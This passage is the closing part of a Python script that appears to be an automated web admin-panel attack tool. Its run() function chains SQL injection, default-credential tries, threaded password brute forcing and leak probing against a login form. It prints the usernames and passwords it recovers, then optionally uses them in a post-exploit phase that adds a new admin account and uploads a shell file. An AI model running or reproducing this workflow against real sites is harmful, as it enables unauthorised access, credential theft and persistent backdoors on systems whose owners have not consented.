    if cfg["usernames"]: usernames = cfg["usernames"]
    fi = phase_form(base_url, panels, thinker, cfg["timeout"], cfg["insecure"])
    if not fi: fail("No form — abort."); return
    sql_hits, cred_hits, brute_hits = [], [], []
    stop = threading.Event()
    if not cfg["no_sqli"]:
        sql_hits = phase_sqli(fi, thinker, cfg["timeout"], cfg["insecure"], cfg["delay"])
    if not cfg["no_creds"]:
        cred_hits = phase_creds(fi, thinker, cfg["timeout"], cfg["insecure"], cfg["delay"])
    if not cfg["no_brute"]:
        pwds = load_wl(cfg["wordlist"])
        if pwds:
            brute_hits = phase_brute(fi, usernames, pwds, thinker,
                                     cfg["threads"], cfg["timeout"],
                                     cfg["insecure"], cfg["delay"], stop)
    if not cfg["no_leaks"]:
        phase_leaks(base_url, cfg["timeout"], cfg["insecure"])

    sec("FINAL REPORT")
    print(f"  {B}Target   :{R} {base_url}")
    print(f"  {B}Platform :{R} {platform}")
    print(f"  {B}Panels   :{R} {len(panels)}")
    for p,st,sc,rs in panels[:10]:
        print(f"     - {p} [{st}] score={sc}")
    print(f"  {B}SQLi     :{R} {len(sql_hits)}")
    for w,p in sql_hits: print(f"     - {w}: {p}")
    print(f"  {B}Default  :{R} {len(cred_hits)}")
    for u,p in cred_hits: print(f"     - {u} / {p}")
    print(f"  {B}Brute    :{R} {len(brute_hits)}")
    for u,p in brute_hits: print(f"     - {u} / {p}")
    thinker.summary()
    if cfg["post_exploit"]:
        u = p = None
        if cfg["post_user"] and cfg["post_pass"]: u,p = cfg["post_user"],cfg["post_pass"]
        elif cred_hits: u,p = cred_hits[0]
        elif brute_hits: u,p = brute_hits[0]
        if u and p:
            phase_post_exploit(base_url,u,p,thinker,cfg["timeout"],
                               cfg["insecure"],cfg["new_admin"],
                               cfg["new_admin_pass"],cfg["shell_file"])
        else:
            fail("No creds for post-exploit.")

# ==============================================================
# ENTRY
# ==============================================================
def main():
    try:
        cfg = collect_config()
        run(cfg)
        print()
        try: safe_input(f"{LYL}  Press ENTER to exit...{R}")
        except EOFError: pass
    except KeyboardInterrupt:
        print(f"\n{LYL}[!] Interrupted.{R}")
        sys.exit(0)
    except EOFError:
        print(f"\n{LRD}[!] stdin closed. Exiting.{R}")
        sys.exit(1)

if __name__ == "__main__":
    main()
